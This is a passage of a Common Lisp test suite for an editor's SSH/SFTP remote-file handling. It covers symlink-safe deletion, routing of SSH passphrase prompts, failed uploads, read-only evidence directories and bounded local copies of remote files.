                            (progn (tuatara.defaults::remote-rimu-work
                                    :move (format nil "/ssh:alice@accountsbox:~aa.txt" there)
                                    (format nil "/ssh:bob@accountsbox:~ab.txt" there) (lambda (&rest skipped) skipped))
                                   "moved")
                          (error (condition) (princ-to-string condition)))))
          (true (probe-file (merge-pathnames "a.txt" dir)) "nothing renamed")
          (tuatara.defaults::remote-rimu-work :move (format nil "/ssh:accountsbox:~aa.txt" there)
                                              (format nil "/ssh:me@accountsbox:~ab.txt" there)
                                              (lambda (&rest skipped) skipped))
          (true (probe-file (merge-pathnames "b.txt" dir)) "moved within one account")))))

(define-test (remote-files delete-goes-into-no-swapped-link)
  ;; a directory listed as one and a link by the time it is deleted is deleted as a link, what it leads to kept
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((there (namestring dir)))
          (ensure-directories-exist (merge-pathnames "victim/" dir))
          (ensure-directories-exist (merge-pathnames "tree/" dir))
          (put-file (merge-pathnames "victim/keep.txt" dir) "x")
          (sb-posix:symlink "../victim" (format nil "~atree/sub" there))
          (tuatara.defaults::remote-delete-tree (format nil "/ssh:box:~atree/sub" there) :directory 1)
          (true (probe-file (merge-pathnames "victim/keep.txt" dir)) "what the link leads to kept")
          (false (tuatara.io:path-kind (format nil "~atree/sub" there) :follow nil) "the link deleted")))))

(defun open-answer-pipe (dir number)
  "Make in DIR the named pipe a script of the process ID NUMBER reads its
answer from, and open it to read without waiting, as the script does: its
file descriptor."
  (let ((path (format nil "~aanswer.~d" (namestring dir) number)))
    (sb-posix:mkfifo path #o600)
    (sb-posix:open path (logior sb-posix:o-rdonly sb-posix:o-nonblock))))

(defun pipe-text (fd)
  "What the pipe open as FD holds, read once, as text; the pipe closed after."
  (let ((buffer (make-array 200 :element-type '(unsigned-byte 8))))
    (unwind-protect
         (let ((got (sb-sys:with-pinned-objects (buffer) (sb-unix:unix-read fd (sb-sys:vector-sap buffer) 200))))
           (and got (sb-ext:octets-to-string (subseq buffer 0 got))))
      (sb-posix:close fd))))

(define-test (remote-files ssh-answer-reaches-its-question)
  ;; two scripts asking at once, their questions in one piece: each answer goes to the script that asked it
  (with-test-directory (dir)
    (let ((asking (tuatara.defaults::open-ssh-asking (namestring dir) "box" :jump nil)))
      (sb-int:encapsulate 'tuatara.defaults::ask-ssh-person 'answered
                          (lambda (function asking text)
                            (declare (ignore function asking))
                            (copy-seq (if (search "passphrase" text) "secret" "code"))))
      (unwind-protect
           (let ((first (open-answer-pipe dir 101)) (second (open-answer-pipe dir 202)))
             (with-open-file (out (merge-pathnames "question" dir) :direction :output
                                  :if-exists :append :element-type '(unsigned-byte 8))
               (write-sequence (sb-ext:string-to-octets
                                (format nil "101~cEnter passphrase for key:~c202~cVerification code:~c"
                                        (code-char 0) (code-char 0) (code-char 0) (code-char 0)))
                               out))
             (loop repeat 2 do (tuatara.defaults::answer-ssh-question asking))
             (is string= (format nil "y~%secret~%") (pipe-text first))
             (is string= (format nil "y~%code~%") (pipe-text second))
             (false (probe-file (merge-pathnames "answer.101" dir)) "its pipe taken away"))
        (sb-int:unencapsulate 'tuatara.defaults::ask-ssh-person 'answered)
        (tuatara.defaults::close-ssh-asking asking)))))

(define-test (remote-files long-ssh-question-refused-once)
  ;; a question longer than the bound is read to its end and answered no once, never split into more questions;
  ;; the script cuts a question by octets whatever the language set
  (true (search "export LC_ALL=C" tuatara.defaults::*ssh-asking-script*))
  (with-test-directory (dir)
    (let ((asking (tuatara.defaults::open-ssh-asking (namestring dir) "box" :jump nil))
          (asked '()))
      (sb-int:encapsulate 'tuatara.defaults::ask-ssh-person 'noted
                          (lambda (function asking text)
                            (declare (ignore function asking))
                            (push (length text) asked)
                            (copy-seq "pw")))
      (unwind-protect
           (progn
             (let ((answer (open-answer-pipe dir 12)))
               ;; a pipe of one page (F_SETPIPE_SZ), as the system gives an account with many open: the question does
               ;; not fit in it, so it is written from a thread of its own, as a script writes it from its process
               (sb-alien:alien-funcall
                (sb-alien:extern-alien "fcntl" (function sb-alien:int sb-alien:int sb-alien:int sb-alien:int))
                (tuatara.defaults::ssh-asking-question asking) 1031 4096)
               (let ((writer (sb-thread:make-thread
                              (lambda ()
                                (with-open-file (out (merge-pathnames "question" dir) :direction :output
                                                     :if-exists :append :element-type '(unsigned-byte 8))
                                  (write-sequence (sb-ext:string-to-octets "12") out)
                                  (write-byte 0 out)
                                  (write-sequence (make-array 9000 :element-type '(unsigned-byte 8)
                                                                   :initial-element 97)
                                                  out)
                                  (write-byte 0 out))))))
                 (loop repeat 5
                       while (consp (tuatara.io:wait-for-fds (list (tuatara.defaults::ssh-asking-question asking)) 1))
                       do (tuatara.defaults::answer-ssh-question asking))
                 (sb-thread:join-thread writer :timeout 30 :default nil))
               (is equal '() asked "not put to you")
               (is = 1 (tuatara.defaults::ssh-asking-asked asking))
               (is string= (format nil "n~%") (pipe-text answer))))
        (sb-int:unencapsulate 'tuatara.defaults::ask-ssh-person 'noted)
        (tuatara.defaults::close-ssh-asking asking)))))

(define-test (remote-files new-file-left-taken-away-at-next-connection)
  ;; a write that fails when no new connection can be made to take its new file away leaves it only until the next
  ;; connection to that server, which takes it away first
  (let ((server (sftp-server-program)) (python (tuatara.io:find-program "python3")))
    (if (not (and server python))
        (skip "no sftp-server or python3 here" (true nil))
        (with-stand-in-sftp (dir log)
          (let* ((there (namestring dir))
                 (target (concatenate 'string there "kept.txt"))
                 (local (concatenate 'string there "local"))
                 (proxy (put-file (merge-pathnames "proxy.py" dir) *refusing-write-proxy*)))
            (flet ((left ()
                     (remove-if-not (lambda (name) (uiop:string-prefix-p ".kept.txt." name))
                                    (mapcar #'file-namestring (uiop:directory-files dir)))))
              (put-file target "as it was")
              (alexandria:write-byte-vector-into-file (make-array 300000 :element-type '(unsigned-byte 8)
                                                                         :initial-element 65)
                                                      local)
              ;; the first connection refuses a write, the second cannot be made, the third is the server as it is
              (setf tuatara.defaults::*ssh-program*
                    (put-program (merge-pathnames "ssh3" dir)
                                 (format nil "#!/bin/sh~%[ \"$1\" = -G ] && exec \"${0%/*}/ssh\" \"$@\"~%~
                                            if [ -e '~athird' ]; then exec '~a'; fi~%~
                                              if [ -e '~amore' ]; then : > '~athird'; exit 1; fi~%~
                                              : > '~amore'~%exec '~a' '~a' '~a'~%"
                                         there server there there there python (namestring proxy) server)))
              (let ((fd (sb-posix:open local sb-posix:o-rdonly)))
                (unwind-protect
                     (true (search "the server failed"
                                   (remote-failure (lambda () (tuatara.defaults::remote-upload
                                                               "box" target fd 300000 :expected (constantly nil))))))
                  (sb-posix:close fd)))
              (true (probe-file (concatenate 'string there "third")) "no connection made to take it away")
              (is = 1 (length (left)) "the new file left for now")
              (true (tuatara.defaults::remote-attributes "box" target))
              (is equal '() (left) "taken away at the next connection")
              (is string= "as it was" (file-text target))))))))

(define-test (remote-files save-fails-when-the-new-file-is-refused-for-want-of-room)
  ;; the server refusing the new file as failed, as a full disk or a quota has it, fails the save there: the file
  ;; itself is not opened to be written over in place
  (let ((tuatara-user:*remote-seconds* 1))
    (with-stand-in-sftp (dir log :answers (server-octets '(:version 3) (list :attrs 1 5 '(:u64 100) #o100644)
                                                         '(:status 2 4 "No space left on device" "")))
      (let* ((local (namestring (put-file (merge-pathnames "local" dir) "new text")))
             (fd (sb-posix:open local sb-posix:o-rdonly)))
        (unwind-protect
             (let ((said (remote-failure (lambda ()
                                           (tuatara.defaults::remote-upload "box" "/srv/notes.txt" fd 8
                                                                            :expected (constantly nil))))))
               (true (search "the server failed (No space left on device)" said) "~a" said)
               (true (search "could not be made beside it" said) "~a" said))
          (sb-posix:close fd))))))

(define-test (remote-files save-beside-a-name-too-long-written-in-place)
  ;; a file whose name leaves no room for the new file's longer one is written over in place, saying why
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((target (concatenate 'string (namestring dir) (make-string 250 :initial-element #\n)))
               (local (namestring (merge-pathnames "local" dir))))
          (put-file (sb-ext:parse-native-namestring target) "old text, longer than the new")
          (put-file local "new text")
          (let ((fd (sb-posix:open local sb-posix:o-rdonly)))
            (unwind-protect
                 (multiple-value-bind (attributes why)
                     (handler-case (tuatara.defaults::remote-upload "box" target fd 8 :expected (constantly nil))
                       (tuatara.io:file-system-error (condition) (values nil (princ-to-string condition))))
                   (is = 8 (getf attributes :size))
                   (true (search "could not be made beside it" why) "~a" why)
                   (is string= "new text" (file-text (sb-ext:parse-native-namestring target))))
              (sb-posix:close fd)))))))

(define-test (remote-files copies-out-offered-on-its-machine)
  ;; a file made from one there is offered beside it there, also when asked with the copy here, and in evidence
  ;; in the home there; it is written there through SFTP under a free name, never in evidence, and read back
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (name (concatenate 'string "/ssh:box:" there "data.csv"))
               (kept tuatara-user:*copy-out-directory*))
          (alexandria:write-string-into-file (format nil "a,b~%") (concatenate 'string there "data.csv"))
          (unwind-protect
               (flet ((offered (path) (tuatara.defaults::copy-out-directory path))
                      (written (path) (tuatara.defaults::copy-out path (lambda () (format nil "# colours~%x~%")))))
                 (setf tuatara-user:*copy-out-directory* "~/")
                 (is string= (concatenate 'string "/ssh:box:" there) (offered name))
                 (remote-session (visit-keys name) (list :until (lambda () (remote-buffer-of name))))
                 (let ((copy (tuatara.buffer:buffer-file (remote-buffer-of name))))
                   (is string= name (tuatara.defaults::copy-out-source-name (tuatara.io:native copy)))
                   (is string= (concatenate 'string "/ssh:box:" there) (offered (tuatara.io:native copy))))
                 (let ((target (concatenate 'string "/ssh:box:" there "data.csv.rowpaint")))
                   (true (search "data.csv.rowpaint" (written target)))
                   (true (search "data.csv (2).rowpaint" (written target)))
                   (is string= (format nil "# colours~%x~%") (file-text (concatenate 'string there "data.csv.rowpaint")))
                   (is = #o600 (logand #o777 (sb-posix:stat-mode
                                              (sb-posix:stat (concatenate 'string there "data.csv (2).rowpaint")))))
                   (multiple-value-bind (fields lines) (tuatara.defaults::read-copied-out-file target "# colours")
                     (is equal '() fields)
                     (is equal '("x") lines)))
                 ;; a name there taken from the question as typed, its ~ left for that machine
                 (is string= "/ssh:box:~/more.rowpaint"
                     (tuatara.io:native (tuatara.io:expand-path "/ssh:box:~/more.rowpaint")))
                 (with-evidence-directories ((list (concatenate 'string "/ssh:box:" there)))
                   (is string= "/ssh:box:~/" (offered name))
                   (true (search "nothing written" (written (concatenate 'string "/ssh:box:" there "more.rowpaint"))))
                   (false (probe-file (concatenate 'string there "more.rowpaint"))))
                 ;; a link there leading into evidence is evidence too: neither offered nor written in
                 (let ((seized (concatenate 'string there "seized/")) (link (concatenate 'string there "out")))
                   (ensure-directories-exist seized)
                   (sb-posix:symlink seized link)
                   (with-evidence-directories ((list (concatenate 'string "/ssh:box:" seized)))
                     (false (tuatara.defaults::remote-directory-writable-p "box" (concatenate 'string link "/")))
                     (true (search "nothing written"
                                   (written (concatenate 'string "/ssh:box:" link "/notes.rowpaint"))))
                     (false (probe-file (concatenate 'string seized "notes.rowpaint")))))
                 ;; a file there larger than asked for is refused before it is brought here
                 (multiple-value-bind (fields why)
                     (tuatara.defaults::read-copied-out-file (concatenate 'string "/ssh:box:" there "data.csv.rowpaint")
                                                             "# colours" :most-octets 4)
                   (false fields)
                   (true (search "holds more than" why) "~a" why)))
            (setf tuatara-user:*copy-out-directory* kept)
            (kill-remote-buffers))))))

(define-test (remote-files local-copies-of-files-there)
  ;; a file there, or a directory's files a test takes, given to a command as copies here without a visit; a file
  ;; here as it is; the copy told by where it came from and used again while the file there is unchanged
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (buffer (tuatara.buffer:make-buffer "*copies*"))
               (pdf-p (lambda (name) (uiop:string-suffix-p (string-downcase name) ".pdf"))))
          (ensure-directories-exist (concatenate 'string there "case/inner/"))
          (dolist (name '("b.pdf" "a.PDF" "c.txt" "d.pdf" "inner/e.pdf"))
            (alexandria:write-string-into-file name (concatenate 'string there "case/" name)))
          (sb-posix:symlink (concatenate 'string there "case/b.pdf") (concatenate 'string there "case/link.pdf"))
          (unwind-protect
               (flet ((copies (name &key (take (constantly t)) most directory)
                        (multiple-value-list (tuatara.defaults::local-copies buffer name take most directory))))
                 (let* ((name (concatenate 'string "/ssh:box:" there "case/c.txt"))
                        (first (copies name))
                        (copy (first (first first))))
                   (is = 0 (second first))
                   (false (tuatara.defaults::remote-name-p copy) "a copy here")
                   (is string= "c.txt" (file-text copy))
                   (is string= name (tuatara.defaults::remote-copy-origin copy))
                   (is string= copy (first (first (copies name))) "the kept copy used again"))
                 (destructuring-bind (paths more)
                     (copies (concatenate 'string "/ssh:box:" there "case/") :take pdf-p :most 2)
                   (is = 1 more "d.pdf past the most asked")
                   (is equal '("a.PDF" "b.pdf") (mapcar #'file-text paths) "sorted; no link, no directory within")
                   (is equal (list (concatenate 'string "/ssh:box:" there "case/a.PDF")
                                   (concatenate 'string "/ssh:box:" there "case/b.pdf"))
                       (mapcar #'tuatara.defaults::remote-copy-origin paths)))
                 (is equal (list (list (concatenate 'string there "case/a.PDF") (concatenate 'string there "case/b.pdf")
                                       (concatenate 'string there "case/d.pdf"))
                                 0)
                     (copies (concatenate 'string there "case") :take pdf-p)
                     "a directory here: its own files")
                 (flet ((refused (name &rest options)
                          (handler-case (progn (apply #'copies name options) "")
                            (tuatara.runtime:refusal (refusal) (princ-to-string refusal)))))
                   (true (search "not there" (refused "/ssh:box:/no/such/file")))
                   (true (search "not a directory"
                                 (refused (concatenate 'string "/ssh:box:" there "case/c.txt") :directory t))))
                 ;; a file here or there looked for in the background, THEN called as the next command
                 (let ((got nil))
                   (remote-session (list :until (lambda ()
                                                  (tuatara.defaults::local-copies-later
                                                   (concatenate 'string there "case/c.txt")
                                                   (lambda (paths more) (setf got (list paths more)))
                                                   :buffer buffer)
                                                  t))
                                   (list :until (lambda () got)))
                   (is equal (list (list (concatenate 'string there "case/c.txt")) 0) got)
                   (setf got nil)
                   (remote-session (list :until (lambda ()
                                                  (tuatara.defaults::local-copies-later
                                                   (concatenate 'string "/ssh:box:" there "case/d.pdf")
                                                   (lambda (paths more) (setf got (list (mapcar #'file-text paths) more)))
                                                   :buffer buffer)
                                                  t))
                                   (list :until (lambda () got)))
                   (is equal '(("d.pdf") 0) got)))
            (tuatara.buffer:kill-buffer buffer)
            (kill-remote-buffers))))))

(define-test (remote-files copied-out-in-pieces)
  ;; a file written a piece at a time, here and on another machine, never held whole
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let ((there (namestring dir))
              (contents (lambda (put) (funcall put "ab") (funcall put (tuatara.text:string-octets "cd")))))
          (true (search "Written to" (tuatara.defaults::copy-out (concatenate 'string there "here.txt") contents
                                                                 :pieces t)))
          (is string= "abcd" (file-text (concatenate 'string there "here.txt")))
          (true (search "Written to /ssh:box:"
                        (tuatara.defaults::copy-out (concatenate 'string "/ssh:box:" there "far.txt") contents
                                                    :pieces t)))
          (is string= "abcd" (file-text (concatenate 'string there "far.txt")))
          (is = #o600 (logand #o777 (sb-posix:stat-mode (sb-posix:stat (concatenate 'string there "far.txt")))))))))

(define-test (remote-files local-copies-let-go-and-bounded)
  ;; copies of a directory's files there are held only until THEN returns, let go of when one fails, no more
  ;; of them than the most, and only with room here for them all; a link put in an entry's place is not
  ;; followed; a directory here that cannot be read says so
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (set (concatenate 'string "/ssh:box:" there "set/"))
               (shut (concatenate 'string there "shut/"))
               (buffer (tuatara.buffer:make-buffer "*copies*"))
               (before (hash-table-count tuatara.defaults::*cache-uses*)))
          (ensure-directories-exist (concatenate 'string there "set/"))
          (ensure-directories-exist shut)
          (dolist (name '("a.pdf" "b.pdf" "c.pdf"))
            (alexandria:write-string-into-file name (concatenate 'string there "set/" name)))
          (sb-posix:symlink (concatenate 'string there "set/a.pdf") (concatenate 'string there "link.pdf"))
          (flet ((copies (name)
                   (multiple-value-list (tuatara.defaults::local-copies buffer name (constantly t) nil nil)))
                 (refused (function)
                   (handler-case (progn (funcall function) "")
                     (serious-condition (condition) (princ-to-string condition)))))
            (unwind-protect
                 (progn
                   (let ((tuatara.defaults::*remote-copies-most* 2))
                     (destructuring-bind (paths more) (copies set)
                       (is = 2 (length paths) "no more than the most")
                       (is = 1 more)))
                   (tuatara.defaults::stop-using-cache buffer)
                   (sb-posix:chmod (concatenate 'string there "set/b.pdf") 0)
                   (true (plusp (length (refused (lambda () (copies set))))) "b.pdf cannot be read")
                   (false (tuatara.defaults::cache-directories-used-by buffer) "a.pdf's copy let go of again")
                   (sb-posix:chmod (concatenate 'string there "set/b.pdf") #o644)
                   (sb-int:encapsulate 'tuatara.io:free-octets 'little
                                       (lambda (function &rest arguments)
                                         (declare (ignore function arguments))
                                         (+ tuatara.io::*snapshot-free-margin* 5)))
                   (unwind-protect
                        (true (search "no room" (refused (lambda () (copies set)))) "15 octets, room for 5")
                     (sb-int:unencapsulate 'tuatara.io:free-octets 'little))
                   (true (search "not a plain file"
                                 (refused (lambda ()
                                            (tuatara.defaults::remote-whole-copy
                                             buffer (concatenate 'string "/ssh:box:" there "link.pdf"))))))
                   (let ((got nil))
                     (remote-session (list :until (lambda ()
                                                    (tuatara.defaults::local-copies-later
                                                     set (lambda (paths more)
                                                           (setf got (list (length paths) more
                                                                           (hash-table-count
                                                                            tuatara.defaults::*cache-uses*))))
                                                     :buffer buffer)
                                                    t))
                                     (list :until (lambda () got)))
                     (is = 3 (first got))
                     (true (> (third got) before) "held while THEN runs")
                     (false (tuatara.defaults::cache-directories-used-by buffer) "not by the buffer")
                     (is = before (hash-table-count tuatara.defaults::*cache-uses*) "let go of after"))
                   ;; THEN returning the job that reads them: held until that job is taken in
                   (let ((reader nil) (go-on (list nil)) (running nil) (held nil))
                     (remote-session (list :until (lambda ()
                                                    (tuatara.defaults::local-copies-later
                                                     set (lambda (paths more)
                                                           (declare (ignore paths more))
                                                           (setf reader
                                                                 (tuatara.defaults::work-later
                                                                  buffer "reading the copies"
                                                                  (lambda ()
                                                                    (loop until (or (car go-on)
                                                                                    (car (tuatara.runtime:current-job-cancel)))
                                                                          do (sleep 0.01)))
                                                                  (lambda (result)
                                                                    (declare (ignore result))
                                                                    (setf held (hash-table-count
                                                                                tuatara.defaults::*cache-uses*))))))
                                                     :buffer buffer)
                                                    t))
                                     (list :until (lambda ()
                                                    (when reader
                                                      (setf running (hash-table-count tuatara.defaults::*cache-uses*)
                                                            (car go-on) t))))
                                     (list :until (lambda () held)))
                     (true (> running before) "held after THEN returned")
                     (true (> held before) "held while its job is taken in")
                     (is = before (hash-table-count tuatara.defaults::*cache-uses*) "let go of once taken in"))
                   (let ((job nil) (seen nil))
                     (remote-session (list :until (lambda ()
                                                    (setf job (tuatara.defaults::local-copies-later
                                                               (concatenate 'string there "set/a.pdf")
                                                               (lambda (paths more)
                                                                 (declare (ignore more))
                                                                 (setf seen paths))
                                                               :buffer buffer))
                                                    t))
                                     (list :until (lambda () seen)))
                     (true job "a file here looked at in the background too"))
                   (sb-posix:chmod shut 0)
                   (true (search "cannot be read" (refused (lambda () (copies shut))))))
              (sb-posix:chmod shut #o755)
              (sb-posix:chmod (concatenate 'string there "set/b.pdf") #o644)
              (tuatara.buffer:kill-buffer buffer)
              (kill-remote-buffers)))))))

(define-test (remote-files local-copies-of-named-files)
  ;; a list of names, files here and there: their names here in step with it, a directory there reached by a link
  ;; too; one gone, a directory or a link there, or more than the most, refused by name and every copy let go of
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (far (concatenate 'string "/ssh:box:" there))
               (buffer (tuatara.buffer:make-buffer "*copies*")))
          (ensure-directories-exist (concatenate 'string there "real/"))
          (dolist (name '("real/b.jpg" "a.jpg" "here.jpg"))
            (alexandria:write-string-into-file name (concatenate 'string there name)))
          (sb-posix:symlink (concatenate 'string there "real") (concatenate 'string there "led"))
          (sb-posix:symlink (concatenate 'string there "a.jpg") (concatenate 'string there "link.jpg"))
          (flet ((copies (&rest names)
                   (multiple-value-list (tuatara.defaults::local-copies buffer names (constantly t) nil nil)))
                 (far (name) (concatenate 'string far name)))
            (unwind-protect
                 (progn
                   (destructuring-bind (paths more)
                       (copies (far "led/b.jpg") (concatenate 'string there "here.jpg") (far "a.jpg"))
                     (is = 0 more)
                     (is equal '("real/b.jpg" "here.jpg" "a.jpg") (mapcar #'file-text paths) "in step")
                     (is string= (concatenate 'string there "here.jpg") (second paths) "a file here is itself"))
                   (tuatara.defaults::stop-using-cache buffer)
                   (is equal '(nil 0) (copies))
                   (flet ((refused (&rest names)
                            (prog1 (handler-case (progn (apply #'copies names) "")
                                     (tuatara.runtime:refusal (refusal) (princ-to-string refusal)))
                              (false (tuatara.defaults::cache-directories-used-by buffer) "nothing held"))))
                     (true (search "gone.jpg is not there" (refused (far "a.jpg") (far "gone.jpg"))))
                     (true (search "gone.jpg is not there"
                                   (refused (far "a.jpg") (concatenate 'string there "gone.jpg"))))
                     (true (search "real is not a plain file" (refused (far "a.jpg") (far "real"))))
                     (true (search "link.jpg is not a plain file" (refused (far "link.jpg"))))
                     (let ((tuatara.defaults::*remote-copies-most* 1))
                       (true (search "2 files on other machines are more than the 1"
                                     (refused (far "a.jpg") (far "real/b.jpg")))))))
              (tuatara.buffer:kill-buffer buffer)
              (kill-remote-buffers)))))))

(defun given-list-read (name)
  "A step waiting until the rimu list called NAME has its files listed and no
work of its own left."
  (list :until (lambda ()
                 (let ((list (tuatara.buffer:find-buffer name)))
                   (and list
                        (tuatara.buffer:buffer-local list 'tuatara.defaults::rimu-listing)
                        (null (tuatara.buffer:buffer-local list 'tuatara.defaults::rimu-search))
                        (null (tuatara.defaults::rimu-list-job list)))))))

(defun given-names (name)
  "The names of the files the rimu list called NAME lists, in order."
  (map 'list #'tuatara.io:listed-name
       (tuatara.defaults::rimu-listing-entries
        (tuatara.defaults::rimu-list-listing (tuatara.buffer:find-buffer name)))))

(define-test (remote-files given-files-listed-there)
  ;; files given to a rimu list, all there: their order kept, named from the directory they are in, the list one of
  ;; that machine, its preview off; looked at again, one gone leaves it; a server not reached leaves it as it was
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir)) (far (concatenate 'string "/ssh:box:" there)))
          (ensure-directories-exist (concatenate 'string there "sub/"))
          (dolist (name '("z.jpg" "sub/m.jpg" "a.jpg"))
            (alexandria:write-string-into-file name (concatenate 'string there name)))
          (unwind-protect
               (progn
                 (remote-session (list :until (lambda ()
                                                (tuatara.defaults::rimu-show-paths
                                                 (list (list (concatenate 'string far "z.jpg"))
                                                       (list (concatenate 'string far "sub/m.jpg")
                                                             (concatenate 'string far "a.jpg")))
                                                 :name "*given*" :words "Three given")
                                                t))
                                 (given-list-read "*given*"))
                 (let ((list (tuatara.buffer:find-buffer "*given*")))
                   (is equal '("z.jpg" "sub/m.jpg" "a.jpg") (given-names "*given*"))
                   (is string= far (tuatara.defaults::rimu-list-directory list))
                   (false (tuatara.defaults::list-preview-p list))
                   (true (search "works on files here"
                                 (tuatara.defaults::rimu-source-refusal 'tuatara.defaults::rimu-diff list)))
                   (false (tuatara.defaults::rimu-source-refusal 'tuatara.defaults::rimu-copy list))
                   (isnt eq list (tuatara.defaults::remote-rimu-list far) "not taken for the directory's own list")
                   (delete-file (concatenate 'string there "z.jpg"))
                   (let ((again (tuatara.defaults::rimu-found-again (tuatara.defaults::rimu-list-listing list))))
                     (is equal '("sub/m.jpg" "a.jpg")
                         (map 'list #'tuatara.io:listed-name (tuatara.defaults::rimu-listing-entries again))))
                   (is string= "Three given; 1 no longer there"
                       (tuatara.defaults::rimu-listing-found
                        (tuatara.defaults::rimu-find-given (tuatara.defaults::rimu-found-p list))))
                   ;; no server: each file kept, as one not examined, never an empty list
                   (tuatara.defaults::close-remote-links)
                   (let ((program tuatara.defaults::*ssh-program*))
                     (unwind-protect
                          (progn
                            (setf tuatara.defaults::*ssh-program* "/bin/false")
                            (let ((entries (tuatara.defaults::rimu-listing-entries
                                            (tuatara.defaults::rimu-found-again
                                             (tuatara.defaults::rimu-list-listing list)))))
                              (is = 3 (length entries))
                              (true (every (lambda (entry)
                                             (search "could not be examined"
                                                     (tuatara.defaults::rimu-unopenable-reason entry)))
                                           entries))))
                       (setf tuatara.defaults::*ssh-program* program)))))
            (let ((list (tuatara.buffer:find-buffer "*given*"))) (when list (tuatara.buffer:kill-buffer list)))
            (kill-remote-lists))))))

(define-test (remote-files given-files-here-and-there)
  ;; files here and on two machines in one list: each named by its whole name, a command working on files here
  ;; refused on the line of one there alone; opened safely, the preview shows one there only from its kept copy, and
  ;; not once it has changed there
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (here (concatenate 'string there "here.txt"))
               (far (concatenate 'string "/ssh:box:" there "far.txt"))
               (other (concatenate 'string "/ssh:shed:" there "other.txt"))
               (user (list :copies)))
          (dolist (name '("here.txt" "far.txt" "other.txt"))
            (alexandria:write-string-into-file name (concatenate 'string there name)))
          (unwind-protect
               (progn
                 (remote-session (list :until (lambda ()
                                                (tuatara.defaults::rimu-show-paths (list (list far here other))
                                                                                   :name "*given*" :words "Given"
                                                                                   :safe t)
                                                t))
                                 (given-list-read "*given*"))
                 (let* ((list (tuatara.buffer:find-buffer "*given*"))
                        (entries (coerce (tuatara.defaults::rimu-listing-entries (tuatara.defaults::rimu-list-listing list))
                                         'list)))
                   (is string= "/" (tuatara.defaults::rimu-list-directory list))
                   (is equal (list far here other)
                       (mapcar (lambda (entry) (tuatara.defaults::rimu-path "/" entry)) entries))
                   (flet ((refusal (entry)
                            (setf (tuatara.buffer:buffer-point list)
                                  (tuatara.defaults::rimu-line-position
                                   list (tuatara.defaults::rimu-entry-line list (tuatara.io:listed-octets entry))))
                            (tuatara.defaults::rimu-source-refusal 'tuatara.defaults::rimu-diff list))
                          (previewed (entry)
                            (handler-case
                                (tuatara.defaults::rimu-source-call-with-entry
                                 (tuatara.defaults::rimu-entry-source list entry) "/" (tuatara.io:listed-octets entry)
                                 (lambda (fd path size) (declare (ignore fd size)) (file-text path)))
                              (tuatara.runtime:refusal (refusal) (princ-to-string refusal)))))
                     (true (search "not on box" (refusal (first entries))))
                     (false (refusal (second entries)) "a file here")
                     (true (search "not on shed" (refusal (third entries))))
                     (true (search "Not read from box unasked" (previewed (first entries))))
                     (tuatara.defaults::local-copies user (list far) (constantly t) nil nil)
                     (tuatara.defaults::stop-using-cache user)
                     (is string= "far.txt" (previewed (first entries)) "the copy kept")
                     (alexandria:write-string-into-file "changed there" (concatenate 'string there "far.txt")
                                                        :if-exists :supersede)
                     (true (search "Changed on box" (previewed (first entries)))))))
            (tuatara.defaults::stop-using-cache user)
            (let ((list (tuatara.buffer:find-buffer "*given*"))) (when list (tuatara.buffer:kill-buffer list))))))))

(define-test (remote-files given-files-there-stay-apart)
  ;; from a list with files on another machine a directory is entered in a list of its own, so that no file marked
  ;; there is taken by a command of a list of files here; a directory given shows no preview of what it holds; / is
  ;; not watched for the list; files there that are evidence have it opened safely
  (if (null (sftp-server-program))
      (skip "no sftp-server here" (true nil))
      (with-stand-in-sftp (dir log)
        (let* ((there (namestring dir))
               (here (concatenate 'string there "here.txt"))
               (sub (concatenate 'string "/ssh:box:" there "sub"))
               (far (concatenate 'string "/ssh:box:" there "far.txt")))
          (ensure-directories-exist (concatenate 'string there "sub/"))
          (alexandria:write-string-into-file "x" (concatenate 'string there "sub/inside.txt"))
          (dolist (name '("here.txt" "far.txt"))
            (alexandria:write-string-into-file name (concatenate 'string there name)))
          (flet ((show (&rest keys)
                   (apply #'remote-session
                          (list :until (lambda ()
                                         (tuatara.defaults::rimu-show-paths (list (list sub far here)) :name "*given*")
                                         t))
                          (given-list-read "*given*") keys))
                 (forget ()
                   (dolist (buffer (copy-list tuatara.buffer:*buffers*))
                     (when (tuatara.defaults::rimu-list-p buffer) (tuatara.buffer:kill-buffer buffer)))))
            (unwind-protect
                 (progn
                   (show (list :until (lambda ()
                                        (let ((list (tuatara.buffer:find-buffer "*given*")))
                                          (tuatara.defaults::rimu-put-mark list far #\>)
                                          (tuatara.defaults::rimu-enter list there)
                                          t))))
                   (let ((list (tuatara.buffer:find-buffer "*given*")))
                     (true (tuatara.defaults::rimu-found-p list) "the files given kept")
                     (true (search "not on box"
                                   (tuatara.defaults::rimu-source-refusal 'tuatara.defaults::rimu-diff list)))
                     (false (tuatara.io:safe-visit-p list))
                     (false (member "/" (tuatara.defaults::rimu-watched-directories) :test #'string=)))
                   (dolist (buffer tuatara.buffer:*buffers*)
                     (when (and (tuatara.defaults::rimu-list-p buffer) (not (tuatara.defaults::rimu-found-p buffer)))
                       (false (member far (tuatara.defaults::rimu-chosen-paths buffer) :test #'equal))))
                   (forget)
                   (let ((f (show "g g P" (list :until (lambda ()
                                                         (let ((state tuatara.defaults::*rimu-preview-state*))
                                                           (and state (tuatara.defaults::rimu-preview-buffer state))))))))
                     (true (tuatara.frontend.fake:fake-frame-showing f "A directory on another machine"))
                     (false (tuatara.frontend.fake:fake-frame-showing f "inside.txt")))
                   (forget)
                   (with-evidence-directories ((list (concatenate 'string "/ssh:box:" there)))
                     (show)
                     (true (tuatara.io:safe-visit-p (tuatara.buffer:find-buffer "*given*")))))
              (forget)))))))

